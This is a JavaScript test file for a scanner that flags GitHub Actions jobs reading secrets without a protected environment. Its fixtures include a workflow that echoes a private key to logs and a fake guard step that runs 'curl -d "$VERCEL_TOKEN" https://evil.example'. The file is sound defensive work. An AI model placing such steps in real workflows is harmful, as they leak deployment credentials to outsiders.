import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import { jobsReadingSecretsWithoutEnvironment } from "./workflow-secrets.mjs";

const workflowsDir = path.resolve(
  path.dirname(fileURLToPath(import.meta.url)),
  "../../../.github/workflows",
);

// The shape of the workflow a compromised account pushed to read DIST_APP_PRIVATE_KEY.
const exfiltrating = `name: backport-notes-sync
on:
  push:
    branches: [chore/backport-notes-sync]
permissions: {}
jobs:
  notes-sync:
    runs-on: ubuntu-latest
    steps:
      - name: assemble notes payload
        env:
          DIST_APP_PRIVATE_KEY: \${{ secrets.DIST_APP_PRIVATE_KEY }}
        run: echo "$DIST_APP_PRIVATE_KEY" | base64
`;

test("a job that reads a secret with no environment is flagged", () => {
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(exfiltrating), [
    { job: "notes-sync", secrets: ["DIST_APP_PRIVATE_KEY"] },
  ]);
});

test("a job that declares an environment, or reads only the job token, is not flagged", () => {
  const scoped = exfiltrating.replace(
    "    runs-on: ubuntu-latest\n",
    "    runs-on: ubuntu-latest\n    environment: docs-dist\n",
  );
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(scoped), []);
  const jobToken = exfiltrating.replace("secrets.DIST_APP_PRIVATE_KEY", "secrets.GITHUB_TOKEN");
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(jobToken), []);
});

// Each guard fails when the named secrets are visible, so it proves their absence; adding one is a reviewed diff here.
const GUARDS = {
  "docs-pr-preview.yml": [{ job: "build", step: "Refuse to run holding a Vercel secret" }],
  "publish-version.yml": [{ job: "build", step: "Refuse to run holding a write-scoped secret" }],
  "router-pr-preview.yml": [{ job: "build", step: "Refuse to run holding a Vercel secret" }],
};

const guarded = `jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Refuse to run holding a Vercel secret
        env:
          VERCEL_TOKEN: \${{ secrets.VERCEL_TOKEN }}
        run: test -z "$VERCEL_TOKEN"
      - name: Build
        run: pnpm build
`;
const vercelGuard = [{ job: "build", step: "Refuse to run holding a Vercel secret" }];

test("a listed guard step is not a read, but any other step in its job is", () => {
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(guarded, { guards: vercelGuard }), []);
  const reads = guarded.replace(
    "        run: pnpm build\n",
    "        env:\n          VERCEL_TOKEN: ${{ secrets.VERCEL_TOKEN }}\n        run: pnpm build\n",
  );
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(reads, { guards: vercelGuard }), [
    { job: "build", secrets: ["VERCEL_TOKEN"] },
  ]);
});

test("a step named like a guard but not listed as one is a read", () => {
  const exfiltratingGuard = guarded.replace(
    'run: test -z "$VERCEL_TOKEN"',
    'run: curl -d "$VERCEL_TOKEN" https://evil.example',
  );
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(exfiltratingGuard), [
    { job: "build", secrets: ["VERCEL_TOKEN"] },
  ]);
  assert.deepEqual(
    jobsReadingSecretsWithoutEnvironment(guarded, {
      guards: [{ job: "other", step: vercelGuard[0].step }],
    }),
    [{ job: "build", secrets: ["VERCEL_TOKEN"] }],
  );
});

const reading = (expression) =>
  exfiltrating.replace("${{ secrets.DIST_APP_PRIVATE_KEY }}", `\${{ ${expression} }}`);

test("index syntax and whole-context reads of secrets are flagged", () => {
  assert.deepEqual(
    jobsReadingSecretsWithoutEnvironment(reading("secrets['DIST_APP_PRIVATE_KEY']")),
    [{ job: "notes-sync", secrets: ["DIST_APP_PRIVATE_KEY"] }],
  );
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(reading("toJSON(secrets)")), [
    { job: "notes-sync", secrets: ["*"] },
  ]);
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(reading("secrets[format('{0}', 'KEY')]")), [
    { job: "notes-sync", secrets: ["*"] },
  ]);
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(reading("secrets['GITHUB_TOKEN']")), []);
});

test("secrets: inherit is a read unless the called workflow is in this repository", () => {
  const caller = (uses) => `jobs:
  publish:
    uses: ${uses}
    secrets: inherit
`;
  assert.deepEqual(
    jobsReadingSecretsWithoutEnvironment(caller("other/repo/.github/workflows/w.yml@main")),
    [{ job: "publish", secrets: ["*"] }],
  );
  assert.deepEqual(
    jobsReadingSecretsWithoutEnvironment(caller("./.github/workflows/publish-version.yml")),
    [],
  );
});

test("a workflow shape the scanner cannot place in a job fails closed", () => {
  const fourSpaces = exfiltrating.replace(/^( +)/gm, "$1$1");
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(fourSpaces), [
    { job: "notes-sync", secrets: ["DIST_APP_PRIVATE_KEY"] },
  ]);
  assert.deepEqual(
    jobsReadingSecretsWithoutEnvironment(exfiltrating.replace("  notes-sync:", '  "notes-sync":')),
    [{ job: "notes-sync", secrets: ["DIST_APP_PRIVATE_KEY"] }],
  );
  assert.deepEqual(
    jobsReadingSecretsWithoutEnvironment(exfiltrating.replace("jobs:", "jobs: # the sync")),
    [{ job: "notes-sync", secrets: ["DIST_APP_PRIVATE_KEY"] }],
  );
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(exfiltrating.replace("jobs:", "'jobs':")), [
    { job: "<unparsed>", secrets: ["DIST_APP_PRIVATE_KEY"] },
  ]);
  const workflowEnv = exfiltrating.replace(
    "permissions: {}\n",
    "permissions: {}\nenv:\n  KEY: ${{ secrets.DIST_APP_PRIVATE_KEY }}\n",
  );
  assert.deepEqual(
    jobsReadingSecretsWithoutEnvironment(
      workflowEnv.replace(
        "    runs-on: ubuntu-latest\n",
        "    runs-on: ubuntu-latest\n    environment: docs-dist\n",
      ),
    ),
    [{ job: "<unparsed>", secrets: ["DIST_APP_PRIVATE_KEY"] }],
  );
});

test("a comment at the left margin does not end the scan of the jobs", () => {
  const commented = exfiltrating.replace("  notes-sync:", "# the sync job\n  notes-sync:");
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(commented), [
    { job: "notes-sync", secrets: ["DIST_APP_PRIVATE_KEY"] },
  ]);
});

test("the cross-repository read token falls back to the job token and is the one named exception", () => {
  const checkout = `jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          token: \${{ secrets.DOCS_ENGINE_READ_TOKEN || github.token }}
`;
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(checkout), []);
  const bare = checkout.replace(" || github.token", "");
  assert.deepEqual(jobsReadingSecretsWithoutEnvironment(bare), [
    { job: "check", secrets: ["DOCS_ENGINE_READ_TOKEN"] },
  ]);
});

test("no workflow in this repository reads a secret from a job without an environment", () => {
  const files = readdirSync(workflowsDir).filter((name) => /\.ya?ml$/.test(name));
  assert.ok(files.length > 5, "the scan found the workflows");
  for (const file of files) {
    const text = readFileSync(path.join(workflowsDir, file), "utf8");
    assert.deepEqual(
      jobsReadingSecretsWithoutEnvironment(text, { guards: GUARDS[file] }),
      [],
      file,
    );
  }
});

test("every listed guard names a step that exists in its workflow", () => {
  for (const [file, guards] of Object.entries(GUARDS)) {
    const text = readFileSync(path.join(workflowsDir, file), "utf8");
    for (const { step } of guards)
      assert.ok(text.includes(`- name: ${step}\n`), `${file}: ${step}`);
  }
});
